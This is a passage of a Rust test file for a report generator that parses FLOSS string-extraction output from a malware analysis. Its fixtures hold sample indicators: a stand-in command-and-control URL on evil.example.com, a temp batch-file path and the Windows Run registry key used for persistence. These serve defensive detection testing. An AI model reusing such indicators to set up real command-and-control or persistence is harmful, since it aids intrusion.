                {"string": "%s\\%s", "offset": 3400, "encoding": "ASCII"},
                {"string": "256.1.1.1 0.1.2.3 08.1.1.1", "offset": 3700, "encoding": "ASCII"},
                {"string": "server 10.9.8.7 ready", "offset": 3800, "encoding": "ASCII"},
                {"string": "http://ocsp.sectigo.com0", "offset": 3900, "encoding": "ASCII"},
                {"string": "aes128-gcm@openssh.com", "offset": 4000, "encoding": "ASCII"}
            ],
            "language_strings": [],
            "language_strings_missed": []
        }
    });
    let report = filtered("floss", floss);
    assert_eq!(
        report.summary.as_deref(),
        Some("2 decoded, 1 stack, 1 tight, 10 static strings; 10 indicators")
    );
    assert!(report.verdict.is_none());
    let ids: Vec<&str> = report.sections.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(
        ids,
        [
            "overview",
            "decoded-strings",
            "stack-strings",
            "tight-strings",
            "decoding-routines",
            "static-strings"
        ]
    );
    let Block::Kv { pairs } = &section(&report, "overview").blocks[0] else {
        panic!("overview starts with a kv block");
    };
    let kv = |k: &str| pairs.iter().find(|p| p.key == k).map(|p| p.value.as_str());
    assert_eq!(kv("Image base"), Some("0x400000"));
    assert_eq!(kv("Decoded strings"), Some("2 (enabled)"));
    assert_eq!(kv("Functions discovered"), Some("120"));
    assert_eq!(kv("Runtime total"), Some("12.35 s"));
    assert_eq!(kv("Runtime language strings"), None);
    assert_eq!(
        rows(&report, "decoded-strings")[0],
        json!({
            "string": "http://evil.example.com:8080/gate.php", "encoding": "ASCII", "address": "0x404000",
            "address_type": "GLOBAL", "decoded_at": "0x401257", "decoding_routine": "0x401000"
        })
    );
    assert_eq!(rows(&report, "stack-strings")[0]["frame_offset"], "0x28");
    assert_eq!(
        rows(&report, "decoding-routines"),
        [
            json!({"address": "0x401000", "score": 0.91, "xrefs_to": 4, "decoded_strings": 2}),
            json!({"address": "0x401100", "score": 0.5, "xrefs_to": 1, "decoded_strings": 0})
        ]
    );
    assert_eq!(
        rows(&report, "static-strings")[1],
        json!({"string": "1.2.3.4.5", "offset": "0x44c", "encoding": "ASCII"})
    );

    let found: Vec<(&str, &str, &str)> = report
        .indicators
        .iter()
        .map(|i| {
            (
                i.kind.as_str(),
                i.value.as_str(),
                i.context.as_deref().unwrap_or(""),
            )
        })
        .collect();
    let decoded = "decoded string at 0x404000 (routine 0x401000, called at 0x401257)";
    for expected in [
        (
            "network.url",
            "http://evil.example.com:8080/gate.php",
            decoded,
        ),
        ("network.domain", "evil.example.com", decoded),
        (
            "network.ipv4",
            "10.1.2.3",
            "decoded string at 0x404064 (routine 0x401000, called at 0x401257)",
        ),
        (
            "network.email",
            "bob@example.org",
            "static string at offset 0xbb8",
        ),
        (
            "host.file_path",
            "C:\\Windows\\Temp\\a.bat",
            "stack string in function 0x401000 at 0x401064",
        ),
        (
            "host.file_path",
            "\\\\server\\share\\f.txt",
            "static string at offset 0xc80",
        ),
        ("network.ipv4", "10.9.8.7", "static string at offset 0xed8"),
        // DER bytes glued to a certificate URL are dropped.
        (
            "network.url",
            "http://ocsp.sectigo.com",
            "static string at offset 0xf3c",
        ),
        (
            "network.domain",
            "ocsp.sectigo.com",
            "static string at offset 0xf3c",
        ),
        (
            "host.registry_key",
            "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            "tight string in function 0x401100 at 0x40112c",
        ),
    ] {
        assert!(
            found.contains(&expected),
            "missing {expected:?} in {found:?}"
        );
    }
    // Version numbers, invalid octets, format strings and SSH algorithm names are not indicators.
    assert!(!found.iter().any(|(_, v, _)| {
        v.contains("1.2.3.4") || v.contains("1.1.1") || v.contains("%s") || v.contains("openssh")
    }));

    // .NET: FLOSS only extracts static strings and the report says so.
    let dotnet = filtered("floss", dotnet_doc());
    assert_eq!(
        dotnet.summary.as_deref(),
        Some("0 decoded, 0 stack, 0 tight, 1 static strings; 0 indicators")
    );
    let ids: Vec<&str> = dotnet.sections.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["overview", "static-strings"]);
    assert!(has_note(section(&dotnet, "overview"), ".NET"));

    // A native PE over 16 MiB: floss-run asks for static strings only (as
    // FLOSS reports it, language "unknown") and the report says why.
    let mut large = dotnet_doc();
    large["metadata"]["language"] = json!("unknown");
    let large = filtered("floss", large);
    assert!(has_note(section(&large, "overview"), "up to 16 MiB"));
}

/// FLOSS output of a static-strings-only run on a .NET assembly.
fn dotnet_doc() -> serde_json::Value {
    json!({
        "metadata": {
            "file_path": "/in/k/x.exe", "version": "3.2.0", "imagebase": 0, "min_length": 4,
            "runtime": {"start_date": "2026-12-05T10:00:00", "total": 0.2, "vivisect": 0, "find_features": 0,
                        "static_strings": 0.1, "language_strings": 0, "stack_strings": 0,
                        "decoded_strings": 0, "tight_strings": 0},
            "language": "dotnet", "language_version": "unknown", "language_selected": ""
        },
        "analysis": {
            "enable_static_strings": true, "enable_stack_strings": false,
            "enable_tight_strings": false, "enable_decoded_strings": false,
            "functions": {"discovered": 0, "library": 0, "analyzed_stack_strings": 0,
                          "analyzed_tight_strings": 0, "analyzed_decoded_strings": 0,
                          "decoding_function_scores": {}}
        },
        "strings": {
            "stack_strings": [], "tight_strings": [], "decoded_strings": [],
            "static_strings": [{"string": "mscoree.dll", "offset": 512, "encoding": "ASCII"}],
            "language_strings": [], "language_strings_missed": []
        }
    })
}
